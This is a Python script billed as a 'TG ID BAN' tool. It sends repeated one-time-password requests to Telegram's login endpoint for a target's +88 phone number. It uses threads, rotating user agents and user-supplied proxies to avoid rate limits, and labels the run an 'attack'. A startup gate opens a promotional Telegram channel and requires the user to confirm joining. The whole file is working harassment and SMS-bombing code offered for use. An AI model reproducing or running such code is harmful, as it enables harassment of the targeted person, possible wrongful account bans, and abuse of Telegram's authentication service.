#!/usr/bin/env python3
# lang: Python 3.10+
# file: tg_ban.py
# dev: MUBIN BRO

import re
import requests
import threading
import random
import time
import os
import sys
import webbrowser
from urllib.parse import urlparse

# ══════════════════════════════════════════════════════════════
#  COLORS
# ══════════════════════════════════════════════════════════════

R  = "\033[0m"
RE = "\033[38;5;196m"
OR = "\033[38;5;202m"
YE = "\033[38;5;226m"
GR = "\033[38;5;46m"
CY = "\033[38;5;51m"
WH = "\033[97m"
GY = "\033[38;5;240m"
BL = "\033[38;5;21m"
MG = "\033[38;5;201m"

# ══════════════════════════════════════════════════════════════
#  BANNER
# ══════════════════════════════════════════════════════════════

def banner():
    os.system('clear' if os.name != 'nt' else 'cls')
    print(RE + r"""
  ⠉⠉⠉⠉⠁⠀⠀⠀⠀⠒⠂⠰⠤⢤⣀⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠛⠻⢤⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠠⠀⠐⠒⠒⠀⠀⠈⠉⠉⠉⠉⢉⣉⣉⣉⣙⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⢀⡀⠤⠒⠒⠉⠁⠀⠀⠀⠀⠳⣤⣀⣀⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠈⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⣶⠛⠛⠉⠛⠛⠶⢦⣤⡐⢀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣰⡿⠁⠀⠀⠀⠀⠀⠀⠀⠈⠉⢳⣦⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠳⡤⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢹⣇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⢷⣤⣀⣀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠉⠙⠛⠛⠳⠶⢶⣦⠤⣄⡀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠳⣄⠉⠑⢄⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠳⡀⠀⠁
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠱⡄⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢰⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⡄
""" + R)

    sub = "  ▓▒░  TG ID BAN  ·  DEV BY MUBIN BRO  ·  SYSTEM FUCKER  ░▒▓"
    C = [RE, OR, YE, OR, RE, MG, RE, OR]
    out = ""
    for i, ch in enumerate(sub):
        out += C[i % len(C)] + ch
    print(out + R)

    print(RE + "  ═" * 38 + R)
    print(f"  {GY}[~]{R} {YE}Telegram Channel :{R} {CY}https://t.me/hello_join_our_chennel{R}")
    print(RE + "  ═" * 38 + R + "\n")

# ══════════════════════════════════════════════════════════════
#  CHANNEL JOIN CHECK
# ══════════════════════════════════════════════════════════════

CHANNEL = "https://t.me/hello_join_our_chennel"

def channel_gate():
    print(f"\n  {RE}╔{'═'*50}╗{R}")
    print(f"  {RE}║{R}  {YE}⚠  JOIN REQUIRED TO USE THIS TOOL  ⚠{R}         {RE}║{R}")
    print(f"  {RE}╠{'═'*50}╣{R}")
    print(f"  {RE}║{R}  {WH}Channel :{R} {CY}{CHANNEL}{R}")
    print(f"  {RE}║{R}  {GY}Opening channel in browser...{R}              {RE}║{R}")
    print(f"  {RE}╚{'═'*50}╝{R}\n")

    time.sleep(1)
    try:
        webbrowser.open(CHANNEL)
    except Exception:
        pass
    time.sleep(2)

    while True:
        ans = input(f"  {RE}[?]{R} {WH}Have you joined the channel? (y/n) :{R} ").strip().lower()
        if ans == "y":
            print(f"\n  {GR}[✔] Access granted. Welcome.{R}\n")
            time.sleep(1)
            break
        else:
            print(f"  {RE}[✘] Join first then press y{R}")
            try:
                webbrowser.open(CHANNEL)
            except Exception:
                pass

# ══════════════════════════════════════════════════════════════
#  PROXY VALIDATION & INPUT
# ══════════════════════════════════════════════════════════════

SUPPORTED_SCHEMES = {"http", "https", "socks4", "socks5", "socks5h"}

def extract_proxy_candidate(raw: str) -> str:
    text = raw.strip().strip('"').strip("'")
    m = re.search(r'(?:--proxy|-x)\s+["\']?([^\s"\']+)', text)
    if m:
        return m.group(1).strip().rstrip("/")
    parts = text.split()
    if len(parts) > 1 and ("://" in parts[0] or ":" in parts[0]):
        return parts[0].strip().rstrip("/")
    return text.rstrip("/")

def normalize_proxy(raw: str):
    p = extract_proxy_candidate(raw)
    if not p:
        return None, "Empty proxy"

    if "://" not in p:
        p = "http://" + p

    parsed = urlparse(p)
    scheme = (parsed.scheme or "").lower()
    if scheme not in SUPPORTED_SCHEMES:
        return None, f"Unsupported scheme '{scheme or 'none'}'"

    if not parsed.hostname or not parsed.port:
        return None, "Invalid host or port (expected host:port)"

    if scheme.startswith("socks"):
        try:
            import socks  # noqa: F401
        except ImportError:
            return None, "SOCKS proxy requires PySocks (pip install requests[socks])"

    return p, None

def get_proxies():
    print(f"\n  {RE}╔{'═'*50}╗{R}")
    print(f"  {RE}║{R}  {OR}⚡  PROXY SETUP{R}                                 {RE}║{R}")
    print(f"  {RE}╠{'═'*50}╣{R}")
    print(f"  {RE}║{R}  {GY}Format examples:{R}                               {RE}║{R}")
    print(f"  {RE}║{R}  {CY}http://user:pass@ip:port{R}                        {RE}║{R}")
    print(f"  {RE}║{R}  {CY}socks5://user:pass@ip:port{R}                      {RE}║{R}")
    print(f"  {RE}║{R}  {CY}http://ip:port{R}  {GY}(no auth){R}                       {RE}║{R}")
    print(f"  {RE}╠{'═'*50}╣{R}")
    print(f"  {RE}║{R}  {YE}Paste proxies or curl proxy lines one by one{R}    {RE}║{R}")
    print(f"  {RE}║{R}  {YE}Empty line = done{R}                               {RE}║{R}")
    print(f"  {RE}╚{'═'*50}╝{R}\n")

    proxies = []
    idx = 1
    while True:
        raw = input(f"  {RE}[{idx}]{R} Proxy: ").strip()
        if not raw:
            break
        clean_proxy, err = normalize_proxy(raw)
        if err:
            print(f"  {RE}    ✘ skipped ({err}){R}")
        else:
            proxies.append(clean_proxy)
            print(f"  {GR}    ✔ added ({clean_proxy}){R}")
            idx += 1

    if not proxies:
        print(f"\n  {OR}[*] No valid proxies — running direct.{R}\n")
    else:
        print(f"\n  {GR}[✔] {len(proxies)} proxies loaded (session only — not saved){R}\n")

    return proxies

# ══════════════════════════════════════════════════════════════
#  USER AGENTS
# ══════════════════════════════════════════════════════════════

UA = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/100.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 15_0 like Mac OS X) AppleWebKit/537.36 Version/15.0 Mobile/15E148 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 11; SM-G998B) AppleWebKit/537.36 Chrome/99.0.4844.73 Mobile Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4) AppleWebKit/605.1.15 Safari/605.1.15",
]

# ══════════════════════════════════════════════════════════════
#  COUNTERS & CONCURRENCY LIMIT
# ══════════════════════════════════════════════════════════════

lock      = threading.Lock()
semaphore = threading.Semaphore(10)
stop_flag = threading.Event()
success   = [0]
failed    = [0]

# ══════════════════════════════════════════════════════════════
#  OTP SENDER
# ══════════════════════════════════════════════════════════════

def send_otp(phone, proxy, idx):
    if stop_flag.is_set():
        return

    url = "https://oauth.telegram.org/auth/request?bot_id=531675494&origin=https%3A%2F%2Ftelegram.org"
    headers = {
        "User-Agent": random.choice(UA),
        "Referer": "https://telegram.org",
        "Content-Type": "application/x-www-form-urlencoded",
        "Connection": "close"
    }
    data = {"phone": f"88{phone}"}
    proxy_map = {"http": proxy, "https": proxy} if proxy else None

    with semaphore:
        if stop_flag.is_set():
            return
        try:
            with requests.Session() as sess:
                resp = sess.post(
                    url,
                    data=data,
                    headers=headers,
                    proxies=proxy_map,
                    timeout=(5, 10)
                )
            with lock:
                if resp.status_code == 200 and "true" in resp.text:
                    success[0] += 1
                    print(f"  {GR}[✔]{R} #{idx:<4} {WH}OTP sent{R}  {GY}proxy={proxy or 'direct'}{R}")
                else:
                    failed[0] += 1
                    short = resp.text[:50].replace("\n", "")
                    print(f"  {RE}[✘]{R} #{idx:<4} {GY}Failed ({resp.status_code}) | {short}{R}")
        except requests.exceptions.RequestException as e:
            with lock:
                failed[0] += 1
                err_msg = str(e).splitlines()[0][:65]
                print(f"  {OR}[!]{R} #{idx:<4} {GY}Error: {err_msg}{R}")

# ══════════════════════════════════════════════════════════════
#  ATTACK
# ══════════════════════════════════════════════════════════════

def start_attack(phone, amount, proxies):
    success[0] = 0
    failed[0]  = 0
    stop_flag.clear()
    threads    = []

    print(f"\n  {RE}{'═'*52}{R}")
    print(f"  {RE}[!]{R} {YE}TARGET  :{R} {WH}+88{phone}{R}")
    print(f"  {RE}[!]{R} {YE}REQUESTS:{R} {WH}{amount}{R}")
    print(f"  {RE}[!]{R} {YE}PROXIES :{R} {WH}{len(proxies) if proxies else 'NONE — DIRECT'}{R}")
    print(f"  {RE}{'═'*52}{R}\n")

    start = time.time()

    try:
        for i in range(1, amount + 1):
            if stop_flag.is_set():
                break
            proxy = random.choice(proxies) if proxies else None
            t = threading.Thread(target=send_otp, args=(phone, proxy, i), daemon=True)
            t.start()
            threads.append(t)
            time.sleep(random.uniform(0.5, 1.5))

        for t in threads:
            while t.is_alive():
                t.join(timeout=0.2)
    except KeyboardInterrupt:
        stop_flag.set()
        print(f"\n  {OR}[!] Stopped by user (Ctrl+C). Waiting for active threads...{R}")
        for t in threads:
            t.join(timeout=2.0)

    ela = round(time.time() - start, 2)
    print(f"\n  {RE}{'═'*52}{R}")
    print(f"  {GR}[✔] Done  |{R} {GR}Success:{R} {WH}{success[0]}{R}  "
          f"{RE}Failed:{R} {WH}{failed[0]}{R}  "
          f"{CY}Time:{R} {WH}{ela}s{R}")
    print(f"  {RE}{'═'*52}{R}\n")

# ══════════════════════════════════════════════════════════════
#  MAIN
# ══════════════════════════════════════════════════════════════

def main():
    banner()
    channel_gate()

    while True:
        proxies = get_proxies()

        print(f"  {RE}╔{'═'*50}╗{R}")
        print(f"  {RE}║{R}  {OR}⚡  ATTACK CONFIG{R}                              {RE}║{R}")
        print(f"  {RE}╚{'═'*50}╝{R}\n")

        phone = input(f"  {RE}[>]{R} {WH}Target Number (without +88) :{R} ").strip()
        while True:
            raw_amt = input(f"  {RE}[>]{R} {WH}Number of Requests          :{R} ").strip()
            if raw_amt.isdigit() and int(raw_amt) > 0:
                amount = int(raw_amt)
                break
            print(f"  {RE}[✘]{R} {GY}Enter a positive number{R}")

        start_attack(phone, amount, proxies)

        proxies = []

        again = input(f"\n  {RE}[?]{R} {WH}Attack again? (y/n) :{R} ").strip().lower()
        if again != "y":
            print(f"\n  {RE}[~]{R} {GY}Session ended. Proxies cleared. Bye.{R}\n")
            sys.exit(0)

        banner()

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n  {RE}[~]{R} {GY}Exited.{R}\n")
        sys.exit(0)